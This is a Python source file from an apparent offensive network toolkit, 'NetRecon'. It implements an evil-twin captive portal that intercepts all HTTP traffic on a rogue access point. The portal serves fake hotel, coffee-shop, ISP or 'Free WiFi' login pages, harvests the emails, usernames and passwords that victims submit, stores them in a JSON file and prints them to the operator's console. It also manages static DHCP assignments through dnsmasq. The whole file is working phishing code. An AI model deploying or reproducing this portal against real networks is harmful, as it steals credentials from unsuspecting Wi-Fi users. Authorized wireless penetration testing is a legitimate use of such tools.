"""
NetRecon — Captive Portal
Lightweight Flask HTTP server that intercepts all HTTP traffic on the rogue
AP subnet, presents a branded login page, and harvests submitted credentials.
"""

from __future__ import annotations

import json
import threading
import time
from pathlib import Path
from typing import Optional

PORTAL_DIR = Path(__file__).parent.parent / "data" / "portal_templates"

TEMPLATES = {
    "default": "default.html",
    "hotel":   "hotel.html",
    "coffee":  "coffee.html",
    "isp":     "isp.html",
    "custom":  None,   # user supplies path via custom_html_path
}

# File for dnsmasq static host assignments (dhcp-host directives)
_STATIC_HOSTS_FILE = Path("/tmp/netrecon_static_hosts.conf")


def generate_static_dhcp_conf(static_map: dict[str, str]) -> str:
    """Generate dnsmasq dhcp-host directives for static MAC→IP assignment.

    Args:
        static_map: ``{"AA:BB:CC:DD:EE:FF": "192.168.100.50", ...}``

    Returns:
        Path to the written config file.

    Example::

        conf = generate_static_dhcp_conf({"AA:BB:CC:DD:EE:FF": "192.168.100.50"})
        # Reload dnsmasq: subprocess.run(["pkill", "-HUP", "dnsmasq"])
    """
    lines = [f"dhcp-host={mac},{ip}" for mac, ip in static_map.items()]
    _STATIC_HOSTS_FILE.write_text("\n".join(lines) + "\n")
    return str(_STATIC_HOSTS_FILE)


class CaptivePortal:
    """Flask-based captive portal server.

    All HTTP requests are intercepted and redirected to the login page.
    Submitted credentials are saved to disk and available via :meth:`get_creds`.

    Usage::

        portal = CaptivePortal(template="hotel", session_dir="output/sessions/et01")
        portal.start()          # non-blocking
        # ...clients connect and submit forms...
        portal.stop()
        print(portal.get_creds())
    """

    def __init__(
        self,
        template:         str = "default",
        session_dir:      str = "output/sessions/evil_twin",
        port:             int = 80,
        redirect_url:     str = "https://www.google.com",
        on_cred:          Optional[callable] = None,
        custom_html_path: Optional[str] = None,
    ):
        """
        Args:
            template:         Built-in template name: default, hotel, coffee, isp, custom.
            session_dir:      Directory to save ``portal_creds.json``.
            port:             HTTP port to listen on (default 80).
            redirect_url:     URL to redirect after credential submission.
            on_cred:          Callback fired with the credential dict on each submission.
            custom_html_path: Path to a custom HTML file (used when template='custom').
        """
        self.template         = template
        self.custom_html_path = Path(custom_html_path) if custom_html_path else None
        self.session_dir      = Path(session_dir)
        self.port             = port
        self.redirect_url     = redirect_url
        self.on_cred          = on_cred

        # Static IP assignment map: {mac → ip}
        self._static_map: dict[str, str] = {}

        self.session_dir.mkdir(parents=True, exist_ok=True)
        self._cred_file   = self.session_dir / "portal_creds.json"
        self._creds: list[dict] = []
        self._thread: Optional[threading.Thread] = None
        self._app = None

        if self._cred_file.exists():
            try:
                self._creds = json.loads(self._cred_file.read_text())
            except Exception:
                pass

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Start the portal HTTP server in a background daemon thread."""
        self._thread = threading.Thread(
            target=self._run_server, daemon=True, name="captive-portal"
        )
        self._thread.start()

    def stop(self) -> None:
        """Signal the Flask server to shut down (best-effort)."""
        try:
            import requests
            requests.get(f"http://127.0.0.1:{self.port}/_shutdown", timeout=1)
        except Exception:
            pass

    def is_running(self) -> bool:
        return bool(self._thread and self._thread.is_alive())

    # ── Static IP assignment ──────────────────────────────────────────────────

    def assign_static_ip(self, mac: str, ip: str) -> str:
        """Reserve a static IP for a client MAC address.

        Updates the dnsmasq static hosts file and signals dnsmasq to reload.
        The next DHCP request from that device will receive the reserved IP.

        Args:
            mac: Client MAC address (e.g. ``"AA:BB:CC:DD:EE:FF"``).
            ip:  IP to assign (must be in ``192.168.100.x`` range).

        Returns:
            Path to the updated static hosts config file.

        Example::

            portal.assign_static_ip("AA:BB:CC:DD:EE:FF", "192.168.100.50")
        """
        import subprocess
        self._static_map[mac.upper()] = ip
        conf = generate_static_dhcp_conf(self._static_map)
        # Signal dnsmasq to reload DHCP leases without restart
        try:
            subprocess.run(["pkill", "-HUP", "dnsmasq"], capture_output=True)
        except Exception:
            pass
        return conf

    def get_static_map(self) -> dict[str, str]:
        """Return the current MAC→IP static assignment map."""
        return dict(self._static_map)

    # ── Credential access ─────────────────────────────────────────────────────

    def get_creds(self) -> list[dict]:
        return list(self._creds)

    def count(self) -> int:
        return len(self._creds)

    # ── Internal server ───────────────────────────────────────────────────────

    def _run_server(self) -> None:
        try:
            from flask import Flask, request, redirect, render_template_string, Response
        except ImportError:
            from netrecon.utils.console import print_warning
            print_warning("Flask not installed — captive portal unavailable. pip install flask")
            return

        app = Flask(__name__)
        html = self._load_template()
        portal = self

        @app.route("/", methods=["GET", "POST"])
        def index():
            if request.method == "POST":
                cred = {
                    "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
                    "ip":        request.remote_addr or "?",
                    "username":  request.form.get("username") or request.form.get("email") or "",
                    "password":  request.form.get("password") or request.form.get("pass") or "",
                    "email":     request.form.get("email") or "",
                }
                portal._store_cred(cred)
                return redirect(portal.redirect_url)
            return render_template_string(html, redirect_url=portal.redirect_url)

        @app.route("/_shutdown")
        def shutdown():
            func = request.environ.get("werkzeug.server.shutdown")
            if func:
                func()
            return "bye"

        # Catch-all redirect to portal
        @app.route("/<path:path>", methods=["GET", "POST"])
        def catch_all(path):
            if request.method == "POST":
                return index()
            return redirect("/")

        import logging
        log = logging.getLogger("werkzeug")
        log.setLevel(logging.ERROR)  # silence Flask request logs

        app.run(host="0.0.0.0", port=self.port, debug=False, use_reloader=False)

    def _load_template(self) -> str:
        # Custom user-supplied HTML file
        if self.custom_html_path and self.custom_html_path.exists():
            return self.custom_html_path.read_text()

        filename = TEMPLATES.get(self.template, "default.html") or "default.html"
        path = PORTAL_DIR / filename
        if path and path.exists():
            return path.read_text()
        return _FALLBACK_TEMPLATE

    def _store_cred(self, cred: dict) -> None:
        from netrecon.utils.console import console
        self._creds.append(cred)
        try:
            self._cred_file.write_text(json.dumps(self._creds, indent=2))
        except Exception:
            pass
        console.print(
            f"[bold red]  🔑 PORTAL CRED[/bold red]  "
            f"[dim]{cred['ip']}[/dim]  "
            f"[bold white]{cred['username']}[/bold white]:[bold yellow]{cred['password']}[/bold yellow]"
        )
        if self.on_cred:
            try:
                self.on_cred(cred)
            except Exception:
                pass


# Minimal inline fallback if template files missing
_FALLBACK_TEMPLATE = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>WiFi Login</title>
<style>
body{font-family:sans-serif;background:#1a1a2e;display:flex;align-items:center;
     justify-content:center;min-height:100vh;margin:0}
.card{background:#fff;border-radius:12px;padding:40px;width:340px;text-align:center;box-shadow:0 8px 32px rgba(0,0,0,.4)}
h2{color:#e94560;margin-bottom:4px}p{color:#666;margin-bottom:24px;font-size:.9em}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:6px;
      box-sizing:border-box;font-size:1em}
button{width:100%;padding:14px;background:#e94560;color:#fff;border:none;border-radius:6px;
       font-size:1em;cursor:pointer;margin-top:8px}
button:hover{background:#c73652}
</style></head>
<body><div class="card">
<h2>📶 Free WiFi</h2>
<p>Sign in to access the internet</p>
<form method="POST" action="/">
  <input type="email"    name="email"    placeholder="Email address" required>
  <input type="password" name="password" placeholder="Password"      required>
  <button type="submit">Connect</button>
</form>
</div></body></html>"""
